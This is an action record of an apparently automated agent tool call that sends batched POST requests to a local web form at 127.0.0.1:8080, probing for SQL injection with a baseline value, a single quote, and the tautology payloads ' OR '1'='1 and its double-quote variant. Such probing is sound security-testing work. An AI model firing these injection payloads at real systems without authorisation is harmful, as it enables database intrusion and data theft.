# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"基线与注入探测：正常值、单引号、恒真 payload 同批对比","directly_call_tool_params_group":[{"identifier":"baseline_post","params":{"form":{"name":"test"},"method":"POST","url":"http://127.0.0.1:8080/","verbose":true},"reason":"正常基线请求","tool_name":"do_http_request"},{"identifier":"quote_probe","params":{"form":{"name":"test'"},"method":"POST","url":"http://127.0.0.1:8080/","verbose":true},"reason":"单引号触发 SQL 错误探测","tool_name":"do_http_request"},{"identifier":"tautology_probe","params":{"form":{"name":"test' OR '1'='1"},"method":"POST","url":"http://127.0.0.1:8080/","verbose":true},"reason":"恒真条件注入探测","tool_name":"do_http_request"},{"identifier":"doublequote_probe","params":{"form":{"name":"test\" OR \"1\"=\"1"},"method":"POST","url":"http://127.0.0.1:8080/","verbose":true},"reason":"双引号恒真注入探测","tool_name":"do_http_request"}],"identifier":"form_inject_probe"}
```

